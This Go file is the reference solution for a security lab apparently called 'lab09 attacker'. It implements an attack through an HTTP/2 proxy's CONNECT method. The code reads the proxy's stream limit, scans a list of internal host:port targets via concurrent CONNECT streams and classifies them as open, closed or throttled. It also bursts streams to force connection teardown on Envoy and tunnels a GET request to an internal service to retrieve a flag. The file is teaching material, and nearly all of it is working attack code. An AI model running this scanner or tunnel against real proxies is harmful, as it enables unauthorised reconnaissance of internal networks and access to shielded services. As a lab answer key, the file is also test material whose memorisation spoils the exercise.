//go:build solution

// lab09 attacker — REFERENCE SOLUTION for attack.go.
//
// This is the completed answer to the six exercise blocks. It compiles only
// under `-tags solution` (built as the `client-solution` binary), so it never
// clashes with the student's attack.go. Do NOT edit this to solve the lab — edit
// attack.go. This file is the source of truth the docs/CP*.md answers are taken
// from; keep the two in sync if the logic ever changes.
package main

import (
	"bytes"
	"fmt"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"
)

// readServerSettings reads frames until the server's SETTINGS arrives, records
// its MAX_CONCURRENT_STREAMS, and acknowledges. Knowing this cap up front is
// what lets the scan stay within the multiplex ceiling (CP1 / CP2b).
func (c *Conn) readServerSettings() error {
	c.nc.SetReadDeadline(time.Now().Add(readTimeout))
	for {
		f, err := c.fr.ReadFrame()
		if err != nil {
			return err
		}
		sf, ok := f.(*http2.SettingsFrame)
		if !ok || sf.IsAck() {
			continue
		}
		if v, ok := sf.Value(http2.SettingMaxConcurrentStreams); ok {
			c.maxStreams = v
		}
		return c.fr.WriteSettingsAck()
	}
}

// allocID returns the next client-initiated stream id. HTTP/2 client streams use
// odd, increasing ids (1, 3, 5, …).
func (c *Conn) allocID() uint32 {
	id := c.nextID
	c.nextID += 2
	return id
}

// writeConnect sends a CONNECT HEADERS frame opening a tunnel to authority
// (host:port). No END_STREAM: the tunnel stays open so DATA can follow.
func (c *Conn) writeConnect(streamID uint32, authority string) error {
	c.hbuf.Reset()
	c.henc.WriteField(hpack.HeaderField{Name: ":method", Value: "CONNECT"})
	c.henc.WriteField(hpack.HeaderField{Name: ":authority", Value: authority})
	return c.fr.WriteHeaders(http2.HeadersFrameParam{
		StreamID:      streamID,
		BlockFragment: c.hbuf.Bytes(),
		EndHeaders:    true,
		EndStream:     false,
	})
}

// classify maps one response frame to an oracle verdict for its stream. ok is
// false when the frame does not resolve a stream (the read-loop skips it).
//
//   :status 200                          -> open   (tunnel established)
//   :status !=200                        -> closed (proxy could not connect)
//   RST REFUSED_STREAM / ENHANCE_YOUR_CALM -> throttled (back off & retry)
//   RST any other code                   -> closed (port itself refused)
func classify(f http2.Frame) (streamID uint32, status, detail string, ok bool) {
	switch fr := f.(type) {
	case *http2.MetaHeadersFrame:
		if fr.PseudoValue("status") == "200" {
			return fr.StreamID, "open", "status 200", true
		}
		return fr.StreamID, "closed", "status " + fr.PseudoValue("status"), true
	case *http2.RSTStreamFrame:
		if fr.ErrCode == http2.ErrCodeRefusedStream || fr.ErrCode == http2.ErrCodeEnhanceYourCalm {
			return fr.StreamID, "throttled", "RST_STREAM " + fr.ErrCode.String(), true
		}
		return fr.StreamID, "closed", "RST_STREAM " + fr.ErrCode.String(), true
	}
	return 0, "", "", false
}

// Scan probes the fixed target list in waves of MAX_CONCURRENT_STREAMS so it
// stays within the multiplex ceiling — a clean open/closed table. Each wave
// still opens up to `cap` concurrent CONNECTs (CP1 evidence) over one TCP flow.
// teardown here is labelled "error" because a well-behaved scan should never
// trip the connection-limit branch.
func (c *Conn) Scan(targets []string) []Result {
	max := int(c.maxStreams)
	if max < 1 {
		max = 1
	}
	var out []Result
	for i := 0; i < len(targets); i += max {
		end := i + max
		if end > len(targets) {
			end = len(targets)
		}
		ids := map[uint32]string{}
		for _, t := range targets[i:end] {
			id := c.allocID()
			if err := c.writeConnect(id, t); err != nil {
				out = append(out, Result{t, "error", err.Error()})
				continue
			}
			ids[id] = t
		}
		out = append(out, c.collect(ids, true, "error", "")...)
	}
	return out
}

// Throttle deliberately bursts n > MAX_CONCURRENT_STREAMS CONNECTs at once to
// exercise the third oracle branch. On Envoy v1.34, exceeding the advertised
// cap is treated as a downstream protocol violation: Envoy tears down the whole
// connection (no per-stream RST_STREAM/REFUSED_STREAM, no GOAWAY frame) — so
// ALL streams, even in-cap ones, are lost. The lesson: this is congestion/limit
// back-pressure, NOT per-port "closed"; a scanner must respect the cap read from
// SETTINGS, pipeline within it, and reconnect/retry — never record "closed".
func (c *Conn) Throttle(authority string, n int) []Result {
	ids := map[uint32]string{}
	for i := 0; i < n; i++ {
		id := c.allocID()
		if err := c.writeConnect(id, authority); err != nil {
			continue
		}
		ids[id] = authority
	}
	detail := fmt.Sprintf("connection torn down: exceeded MAX_CONCURRENT_STREAMS=%d (respect cap & retry; NOT closed)", c.maxStreams)
	return c.collect(ids, false, "throttled", detail)
}

// Tunnel opens one CONNECT, and on :status 200 sends an HTTP/1.1 GET as DATA to
// the internal service, returning the response bytes (which carry the flag).
func (c *Conn) Tunnel(authority string) (string, error) {
	id := c.allocID()
	if err := c.writeConnect(id, authority); err != nil {
		return "", err
	}
	c.nc.SetReadDeadline(time.Now().Add(readTimeout))
	// Wait for the CONNECT response.
	for {
		f, err := c.fr.ReadFrame()
		if err != nil {
			return "", err
		}
		if mh, ok := f.(*http2.MetaHeadersFrame); ok && mh.StreamID == id {
			if mh.PseudoValue("status") != "200" {
				return "", fmt.Errorf("CONNECT failed: status %s", mh.PseudoValue("status"))
			}
			break
		}
		if rst, ok := f.(*http2.RSTStreamFrame); ok && rst.StreamID == id {
			return "", fmt.Errorf("CONNECT reset: %s", rst.ErrCode)
		}
	}
	req := "GET / HTTP/1.1\r\nHost: internal-a\r\nConnection: close\r\n\r\n"
	if err := c.fr.WriteData(id, false, []byte(req)); err != nil {
		return "", err
	}
	// Read the tunneled response.
	var buf bytes.Buffer
	c.nc.SetReadDeadline(time.Now().Add(readTimeout))
	for {
		f, err := c.fr.ReadFrame()
		if err != nil {
			break
		}
		switch fr := f.(type) {
		case *http2.DataFrame:
			if fr.StreamID == id {
				buf.Write(fr.Data())
				if fr.StreamEnded() {
					return buf.String(), nil
				}
			}
		case *http2.RSTStreamFrame:
			if fr.StreamID == id {
				if buf.Len() > 0 {
					return buf.String(), nil
				}
				return "", fmt.Errorf("stream reset: %s", fr.ErrCode)
			}
		case *http2.PingFrame:
			if !fr.IsAck() {
				c.fr.WritePing(true, fr.Data)
			}
		}
	}
	if buf.Len() == 0 {
		return "", fmt.Errorf("no response data")
	}
	return buf.String(), nil
}
